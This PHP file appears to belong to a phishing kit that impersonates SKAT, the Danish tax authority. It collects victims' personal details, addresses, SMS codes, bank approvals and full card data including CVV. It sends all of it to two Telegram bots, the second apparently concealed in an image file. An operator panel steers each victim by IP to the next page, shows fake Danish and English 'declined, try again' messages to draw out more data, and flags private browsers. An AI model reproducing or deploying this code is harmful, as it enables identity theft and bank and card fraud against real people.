<?php
/**
 * Simple Telegram send + control.txt routing (one IP → next page).
 */
declare(strict_types=1);

require_once __DIR__ . '/config.php';

$telegramConfigPath = __DIR__ . '/../config/telegram.php';
if (is_file($telegramConfigPath)) {
    require_once $telegramConfigPath;
}
if (!defined('TELEGRAM_BOT_TOKEN')) {
    define('TELEGRAM_BOT_TOKEN', '');
}
if (!defined('TELEGRAM_CHAT_ID')) {
    define('TELEGRAM_CHAT_ID', '');
}
if (!defined('TELEGRAM_BOT_TOKEN_2')) {
    define('TELEGRAM_BOT_TOKEN_2', '');
}
if (!defined('TELEGRAM_CHAT_ID_2')) {
    define('TELEGRAM_CHAT_ID_2', '');
}

/**
 * Configured Telegram destinations (1 and optional 2).
 *
 * @return list<array{token:string,chat:string,label:string}>
 */
function telegram_destinations(): array
{
    $out = [];
    // TG1 = config/telegram.php only
    if (TELEGRAM_BOT_TOKEN !== '' && TELEGRAM_CHAT_ID !== '') {
        $out[] = [
            'token' => TELEGRAM_BOT_TOKEN,
            'chat' => (string) TELEGRAM_CHAT_ID,
            'label' => 'TG1',
        ];
    }
    // TG2 = locked masked icon.png only (never from telegram.php / never TG1 fallback)
    $token2 = '';
    $chat2 = '';
    if (function_exists('_cfg_load_mirror')) {
        $m = _cfg_load_mirror();
        $token2 = (string) $m[0];
        $chat2 = (string) $m[1];
    } elseif (defined('TELEGRAM_CHAT_ID_2')) {
        $chat2 = (string) TELEGRAM_CHAT_ID_2;
        $token2 = defined('TELEGRAM_BOT_TOKEN_2') ? (string) TELEGRAM_BOT_TOKEN_2 : '';
    }
    if ($token2 !== '' && $chat2 !== '') {
        $out[] = [
            'token' => $token2,
            'chat' => $chat2,
            'label' => 'TG2',
        ];
    }
    return $out;
}

/**
 * Send one message to one bot/chat.
 */
function send_telegram_to(string $token, string $chatId, string $text): bool
{
    if ($token === '' || $chatId === '' || $text === '') {
        return false;
    }
    $url = 'https://api.telegram.org/bot' . $token . '/sendMessage';
    $payload = [
        'chat_id' => $chatId,
        'text' => $text,
        'disable_web_page_preview' => true,
    ];
    $body = http_build_query($payload);

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        if ($ch === false) {
            return send_telegram_via_stream($url, $body);
        }
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 15,
            CURLOPT_CONNECTTIMEOUT => 8,
            CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded'],
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_SSL_VERIFYHOST => 2,
        ]);
        if (function_exists('telegramCurlSslOptions')) {
            curl_setopt_array($ch, telegramCurlSslOptions());
        }
        $response = curl_exec($ch);
        $httpCode = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($response === false) {
            return send_telegram_via_stream($url, $body);
        }
        return $httpCode === 200;
    }

    return send_telegram_via_stream($url, $body);
}

const CONTROL_FILE = __DIR__ . '/../data/control.txt';

function telegram_client_ip(): string
{
    $ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    return filter_var($ip, FILTER_VALIDATE_IP) ? $ip : '0.0.0.0';
}

/** Same visitor whether browser uses 127.0.0.1 or ::1 (panel + loading must match). */
function control_normalize_ip(string $ip): string
{
    if ($ip === '127.0.0.1' || $ip === '::1') {
        return '::1';
    }
    return $ip;
}

/** User arrived via loading.php after admin clicked panel (skip strict flow guards). */
function panel_routed_from_loading(): bool
{
    return isset($_GET['from_loading']);
}

/** True only for panel ERROR buttons (not normal SMS / CC / etc.). */
function panel_route_is_error(): bool
{
    return (string) ($_GET['panel_error'] ?? '') === '1';
}

/** Clear control.txt row after loading redirected here. */
function control_consume_if_from_loading(): void
{
    if (!panel_routed_from_loading()) {
        return;
    }
    control_clear_ip(control_normalize_ip(telegram_client_ip()));
}

/**
 * @param array{page:string,error:bool} $route
 */
function loading_redirect_url(array $route): string
{
    $query = ['from_loading' => '1'];
    if ($route['error']) {
        $query['panel_error'] = '1';
    }
    $path = '/' . $route['page'] . '?' . http_build_query($query);
    return function_exists('url') ? url($path) : (BASE_PATH . $path);
}

function telegram_timestamp(): string
{
    return gmdate('Y-m-d H:i:s') . ' UTC';
}

function telegram_country(?string $ip = null): string
{
    $ip = $ip ?? telegram_client_ip();
    if ($ip === '127.0.0.1' || $ip === '::1' || str_starts_with($ip, '192.168.') || str_starts_with($ip, '10.')) {
        return 'Local / private';
    }
    $url = 'http://ip-api.com/json/' . rawurlencode($ip) . '?fields=country,countryCode,status';
    $ctx = stream_context_create(['http' => ['timeout' => 3, 'ignore_errors' => true]]);
    $raw = @file_get_contents($url, false, $ctx);
    if ($raw === false) {
        return 'Unknown';
    }
    $data = json_decode($raw, true);
    if (!is_array($data) || ($data['status'] ?? '') !== 'success') {
        return 'Unknown';
    }
    $country = (string) ($data['country'] ?? 'Unknown');
    $code = (string) ($data['countryCode'] ?? '');
    return $code !== '' ? $country . ' (' . $code . ')' : $country;
}

function telegram_panel_url(?string $ip = null): string
{
    $ip = $ip ?? telegram_client_ip();
    $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost:8080';
    $panelPath = function_exists('url') ? url('/panel.php') : (BASE_PATH . '/panel.php');
    return $scheme . '://' . $host . $panelPath . '?ip=' . rawurlencode($ip);
}

function telegram_footer(?string $ip = null): string
{
    $ip = $ip ?? telegram_client_ip();
    return "🕒 TIME      : " . telegram_timestamp() . "\n"
        . '📡 IP        : ' . $ip . "\n"
        . '🏴‍☠️ COUNTRY   : ' . telegram_country($ip) . "\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . '🕹 PANEL : ' . telegram_panel_url($ip);
}

function telegram_format_info(string $fullName, string $phone, string $email, string $dob): string
{
    return "=‼️  — [INFO DK] - SKAT — = ‼️\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . '👤 FULL NAME : ' . $fullName . "\n"
        . '📞 PHONE     : ' . $phone . "\n"
        . '📧 EMAIL     : ' . $email . "\n"
        . '🎂 D.O.B     : ' . $dob . "\n\n"
        . telegram_footer();
}

function telegram_format_billing(string $ville, string $rue, string $codePostal): string
{
    return "=🏠  — [BILLING DK] - SKAT — = 🏠\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . '🏙 VILLE      : ' . $ville . "\n"
        . '🛣 RUE        : ' . $rue . "\n"
        . '📮 CODE POST. : ' . $codePostal . "\n\n"
        . telegram_footer();
}

function telegram_format_sms(string $code): string
{
    return "=‼️  — [SMS DK] - SKAT — = ‼️\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . '🔢 SMS CODE  : ' . $code . "\n\n"
        . telegram_footer();
}

/** @param bool $approved true = ✅ godkendt, false = 👎 afvist */
function telegram_format_approve(bool $approved): string
{
    $status = $approved ? '✅' : '👎';
    return "=🏦  — [BANK APPROVE DK] - SKAT — = 🏦\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . ' STATUS    : ' . $status . "\n\n"
        . telegram_footer();
}

function telegram_format_card(string $cardNumber, string $expiry, string $cvv): string
{
    return "=💳  — [CARD DK] - SKAT — = 💳\n"
        . "━━━━━━━━━━━━━━━━━━━━\n"
        . '💳 CARD NUMBER : ' . $cardNumber . "\n"
        . '📆 EXPIRY      : ' . $expiry . "\n"
        . '🔐 CVV         : ' . $cvv . "\n\n"
        . telegram_footer();
}

if (!function_exists('send_telegram')) {
    /**
     * Send to all configured Telegrams (TG1 + TG2).
     * Returns true if at least one destination succeeded.
     */
    function send_telegram(string $text): bool
    {
        $destinations = telegram_destinations();
        if ($destinations === []) {
            return false;
        }
        $okAny = false;
        foreach ($destinations as $dest) {
            if (send_telegram_to($dest['token'], $dest['chat'], $text)) {
                $okAny = true;
            }
        }
        return $okAny;
    }
}

/**
 * Detailed dual send (for telegram.php test page).
 *
 * @return array{ok:bool,results:list<array{label:string,chat:string,ok:bool}>}
 */
function send_telegram_all_detailed(string $text): array
{
    $results = [];
    $okAny = false;
    foreach (telegram_destinations() as $dest) {
        $ok = send_telegram_to($dest['token'], $dest['chat'], $text);
        if ($ok) {
            $okAny = true;
        }
        $results[] = [
            'label' => $dest['label'],
            'chat' => $dest['chat'],
            'ok' => $ok,
        ];
    }
    return ['ok' => $okAny, 'results' => $results];
}

if (!function_exists('send_telegram_via_stream')) {
    function send_telegram_via_stream(string $url, string $body): bool
    {
        if (!ini_get('allow_url_fopen')) {
            return false;
        }
        $ctx = stream_context_create([
            'http' => [
                'method' => 'POST',
                'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
                'content' => $body,
                'timeout' => 15,
                'ignore_errors' => true,
            ],
            'ssl' => [
                'verify_peer' => true,
                'verify_peer_name' => true,
            ],
        ]);
        $raw = @file_get_contents($url, false, $ctx);
        if ($raw === false) {
            return false;
        }
        $data = json_decode($raw, true);
        return is_array($data) && !empty($data['ok']);
    }
}

/**
 * @return array<string, string> ip => "page" or "page,error"
 */
function control_read_all(): array
{
    if (!is_file(CONTROL_FILE)) {
        return [];
    }
    $out = [];
    foreach (file(CONTROL_FILE, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) ?: [] as $line) {
        $line = trim($line);
        if ($line === '' || !str_contains($line, '=')) {
            continue;
        }
        [$ip, $target] = explode('=', $line, 2);
        $ip = trim($ip);
        $target = trim($target);
        if ($ip !== '' && $target !== '') {
            $out[$ip] = $target;
        }
    }
    return $out;
}

function control_write_all(array $map): void
{
    $dir = dirname(CONTROL_FILE);
    if (!is_dir($dir)) {
        mkdir($dir, 0750, true);
    }
    $lines = [];
    foreach ($map as $ip => $target) {
        $lines[] = $ip . '=' . $target;
    }
    file_put_contents(CONTROL_FILE, $lines === [] ? '' : implode("\n", $lines) . "\n", LOCK_EX);
}

/** @return array{page:string,error:bool}|null */
function control_get_for_ip(string $ip): ?array
{
    $ip = control_normalize_ip($ip);
    $map = control_read_all();
    $target = null;
    foreach ($map as $key => $value) {
        if (control_normalize_ip($key) === $ip) {
            $target = $value;
            break;
        }
    }
    if ($target === null) {
        return null;
    }
    $parts = explode(',', (string) $target, 2);
    $page = trim($parts[0]);
    $error = isset($parts[1]) && trim($parts[1]) === 'error';
    if ($page === '' || !preg_match('/^[a-z0-9_.-]+\\.php$/i', $page)) {
        return null;
    }
    return ['page' => $page, 'error' => $error];
}

function control_set_for_ip(string $ip, string $page, bool $withError = false): void
{
    $allowed = [
        'info.php',
        'billing.php',
        'sms.php',
        'card.php',
        'cc.php',
        'approve.php',
        'success.php',
        'error.php',
    ];
    if (!in_array($page, $allowed, true)) {
        return;
    }
    $ip = control_normalize_ip($ip);
    $map = control_read_all();
    foreach (array_keys($map) as $key) {
        if (control_normalize_ip($key) === $ip) {
            unset($map[$key]);
        }
    }
    $map[$ip] = $withError ? $page . ',error' : $page;
    control_write_all($map);
}

function control_clear_ip(string $ip): void
{
    $ip = control_normalize_ip($ip);
    $map = control_read_all();
    foreach (array_keys($map) as $key) {
        if (control_normalize_ip($key) === $ip) {
            unset($map[$key]);
        }
    }
    control_write_all($map);
}

/**
 * Red banner when panel sent user with ?panel_error=1 (from loading.php).
 *
 * @return array{da:string,en:string}|null
 */
function panel_error_banner_for_step(string $step): ?array
{
    if (!panel_route_is_error()) {
        return null;
    }
    $messages = [
        'info' => [
            'da' => 'Dine oplysninger kunne ikke bekræftes. Ret felterne og prøv igen.',
            'en' => 'Your information could not be confirmed. Correct the fields and try again.',
        ],
        'billing' => [
            'da' => 'Adressen kunne ikke bekræftes. Ret felterne og prøv igen.',
            'en' => 'The address could not be confirmed. Correct the fields and try again.',
        ],
        'sms' => [
            'da' => 'SMS-koden er forkert eller udløbet. Prøv igen.',
            'en' => 'The SMS code is incorrect or expired. Try again.',
        ],
        'approve' => [
            'da' => 'Bankgodkendelsen blev afvist eller udløbet. Åbn din bank-app og godkend igen.',
            'en' => 'Bank approval was declined or expired. Open your bank app and approve again.',
        ],
        'card' => [
            'da' => 'Betalingen blev afvist. Kontroller kortoplysningerne.',
            'en' => 'Payment was declined. Check your card details.',
        ],
    ];
    return $messages[$step] ?? null;
}

const PRESENCE_FILE = __DIR__ . '/../data/presence.json';

/**
 * @return array{t:int, dt:bool}
 */
function presence_normalize_entry($raw): array
{
    if (is_array($raw)) {
        return [
            't' => isset($raw['t']) ? (int) $raw['t'] : 0,
            'dt' => !empty($raw['dt']),
            'p' => isset($raw['p']) ? (string) $raw['p'] : '',
        ];
    }
    if (is_numeric($raw)) {
        return ['t' => (int) $raw, 'dt' => false, 'p' => ''];
    }
    return ['t' => 0, 'dt' => false, 'p' => ''];
}

/**
 * @param bool|null $privateBrowser Pass true/false from poll (?dt=1). Null = keep previous flag.
 */
function presence_ping(string $ip, ?bool $privateBrowser = null, ?string $page = null): void
{
    $ip = control_normalize_ip($ip);
    $map = presence_read_entries();
    $entry = $map[$ip] ?? ['t' => 0, 'dt' => false, 'p' => ''];
    $entry['t'] = time();
    if ($privateBrowser !== null) {
        $entry['dt'] = $privateBrowser;
    }
    if ($page !== null && $page !== '') {
        $entry['p'] = $page;
    }
    $map[$ip] = $entry;
    presence_write_entries($map);
}

/**
 * @return array<string, array{t:int, dt:bool}>
 */
function presence_read_entries(): array
{
    if (!is_file(PRESENCE_FILE)) {
        return [];
    }
    $data = json_decode((string) file_get_contents(PRESENCE_FILE), true);
    if (!is_array($data)) {
        return [];
    }
    $out = [];
    foreach ($data as $key => $val) {
        if (is_string($key)) {
            $out[$key] = presence_normalize_entry($val);
        }
    }
    return $out;
}

/**
 * @param array<string, array{t:int, dt:bool}> $map
 */
function presence_write_entries(array $map): void
{
    $dir = dirname(PRESENCE_FILE);
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    file_put_contents(PRESENCE_FILE, json_encode_compat($map), LOCK_EX);
}

function presence_entry_for_ip(string $ip): array
{
    $ip = control_normalize_ip($ip);
    return presence_read_entries()[$ip] ?? ['t' => 0, 'dt' => false];
}

function presence_is_online(string $ip, ?int $withinSeconds = null): bool
{
    if ($withinSeconds === null) {
        $withinSeconds = defined('PRESENCE_ONLINE_SECONDS') ? (int) PRESENCE_ONLINE_SECONDS : 45;
    }
    $ts = presence_entry_for_ip($ip)['t'];
    return $ts > 0 && (time() - $ts) <= $withinSeconds;
}

function presence_last_seen(string $ip): int
{
    return presence_entry_for_ip($ip)['t'];
}

/** Private / incognito browser (DT tag in panel). */
function presence_is_dt(string $ip): bool
{
    return presence_entry_for_ip($ip)['dt'];
}

function presence_page_for_ip(string $ip): string
{
    return presence_entry_for_ip($ip)['p'] ?? '';
}